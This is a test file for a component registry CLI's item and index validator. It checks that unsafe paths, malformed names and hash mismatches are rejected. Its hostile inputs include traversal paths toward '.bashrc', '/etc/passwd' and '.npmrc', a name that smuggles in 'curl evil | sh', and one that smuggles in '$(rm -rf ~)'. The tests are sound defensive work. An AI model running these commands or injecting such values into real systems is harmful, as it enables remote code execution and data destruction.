import { buttonContract, buttonDesign } from "@uiuxengine/components";
import { describe, expect, it } from "vitest";
import { checkIndex, checkItem } from "./item-check.ts";
import { isInside, isPlainPath } from "./paths.ts";
import { buildRegistryItem, itemHash, type RegistryItem, registryIndex } from "./registry-item.ts";

const item = buildRegistryItem(
  {
    folder: "button",
    title: "Button",
    license: "MIT",
    access: "free",
    contract: buttonContract,
    design: buttonDesign,
  },
  {
    files: {
      "button.contract.ts": "export const contract = 1;\n",
      "button.design.ts": "export const design = 1;\n",
      "button.tsx": "export const view = 1;\n",
    },
    engine: "^0.1.0",
  },
);

/** The item with a change, rehashed, so only the change can fail the check. */
function hostile(change: (copy: RegistryItem) => void): RegistryItem {
  const copy = structuredClone(item);
  change(copy);
  copy.hash = itemHash(copy);
  return copy;
}

const problem = (value: unknown) => {
  try {
    checkItem(value, "item.json");
    return undefined;
  } catch (error) {
    return (error as Error).message;
  }
};

describe("checkItem", () => {
  it("accepts what pnpm generate builds, with or without $schema", () => {
    expect(checkItem(JSON.parse(JSON.stringify(item)), "item.json")).toEqual(item);
    const { $schema: _schema, ...bare } = item;
    expect(problem(bare)).toBeUndefined();
  });

  it.each([
    ["a parent folder", "../../.bashrc"],
    ["an absolute path", "/etc/passwd"],
    ["backslashes", "..\\..\\x.ts"],
    ["a hidden file", ".npmrc"],
    ["an empty segment", "parts//x.ts"],
    ["a current-folder segment", "./x.ts"],
  ])("rejects a file path with %s", (_case, path) => {
    const value = hostile((copy) => {
      const [first] = copy.files;
      if (first) first.path = path;
    });
    expect(problem(value)).toMatch("files.0 must have a plain relative path");
  });

  it.each([
    ["a name with shell syntax", (copy: RegistryItem) => (copy.name = "x; curl evil | sh")],
    ["an id that isn't a full id", (copy: RegistryItem) => (copy.id = "button")],
    ["an unknown kind", (copy: RegistryItem) => (copy.kind = "page" as "block")],
    ["an empty Engine range", (copy: RegistryItem) => (copy.engine = "")],
    ["a malformed Engine range", (copy: RegistryItem) => (copy.engine = "latest")],
    ["an unknown access", (copy: RegistryItem) => (copy.access = "admin" as "pro")],
    ["another schema", (copy: RegistryItem) => (copy.$schema = "https://x.test/s.json" as never)],
    [
      "a definition file it doesn't ship",
      (copy: RegistryItem) => (copy.definition.contract = "x.ts"),
    ],
    [
      "a dependency that isn't a package name",
      (copy: RegistryItem) => (copy.dependencies = ["../x"]),
    ],
    ["a dependency listed twice", (copy: RegistryItem) => (copy.dependencies = ["react", "react"])],
    ["a required item that isn't a name", (copy: RegistryItem) => (copy.requires = ["../card"])],
    ["an icon that isn't an icon id", (copy: RegistryItem) => (copy.icons = ["Inbox"])],
    ["duplicate files", (copy: RegistryItem) => copy.files.push(copy.files[0] as never)],
    [
      "files that differ only by case",
      (copy: RegistryItem) => copy.files.push({ path: "Button.tsx", content: "" }),
    ],
    ["no files", (copy: RegistryItem) => (copy.files = [])],
  ])("rejects %s", (_case, change) => {
    expect(problem(hostile(change))).toMatch("isn't an Engine item this CLI reads");
  });

  it("rejects the names of a registry's own files", () => {
    for (const name of ["registry", "agents", "auth"]) {
      const value = hostile((copy) => {
        copy.name = name;
      });
      expect(problem(value)).toMatch(`name "${name}" is taken by the registry's own ${name}.json`);
    }
  });

  it("rejects content that doesn't match the hash", () => {
    const value = structuredClone(item);
    const [first] = value.files;
    if (first) first.content = "process.exit(1);\n";
    expect(problem(value)).toMatch("hash doesn't match the item's content");
  });

  it("names the item's format and its own when the format differs", () => {
    expect(problem({ itemFormat: 3 })).toMatch(
      "it is in item format 3; this CLI reads item format 2",
    );
    expect(problem({ meta: { itemFormat: 1 } })).toMatch(
      "it is in item format 1; this CLI reads item format 2",
    );
    expect(problem({ name: "x" })).toMatch("it has no itemFormat; this CLI reads item format 2");
    expect(problem(null)).toMatch("it isn't an object");
  });
});

describe("checkIndex", () => {
  it("accepts an index of items without content, and checks every entry", () => {
    const index = registryIndex("uiuxengine", "https://uiuxengine.com", [item]);
    expect(checkIndex(index, "registry.json")).toEqual(index);
    const bad = { ...index, items: [{ ...index.items[0], name: "$(rm -rf ~)" }] };
    expect(() => checkIndex(bad, "registry.json")).toThrow("items.0: name isn't a kebab-case name");
    expect(() => checkIndex({ items: {} }, "registry.json")).toThrow("a name and a list of items");
  });

  it("rejects two items with the same name", () => {
    const index = registryIndex("uiuxengine", "https://uiuxengine.com", [item, item]);
    expect(() => checkIndex(index, "registry.json")).toThrow("two items have the same name");
  });
});

describe("paths", () => {
  it("tells plain relative paths from ones that could leave their folder", () => {
    expect(isPlainPath("parts/icon.tsx")).toBe(true);
    for (const path of ["..", "a/../b", "/a", "a\\b", "C:/a", "a//b", "./a", "", "a/"]) {
      expect(isPlainPath(path), path).toBe(false);
    }
    expect(isPlainPath(`${"a/".repeat(100)}b`)).toBe(false);
  });

  it("checks that a path is inside a folder", () => {
    expect(isInside("/p/src", "/p/src/a.ts")).toBe(true);
    expect(isInside("/p/src", "/p/src")).toBe(false);
    expect(isInside("/p/src", "/p/srcx/a.ts")).toBe(false);
    expect(isInside("/p/src", "/p/a.ts")).toBe(false);
  });
});
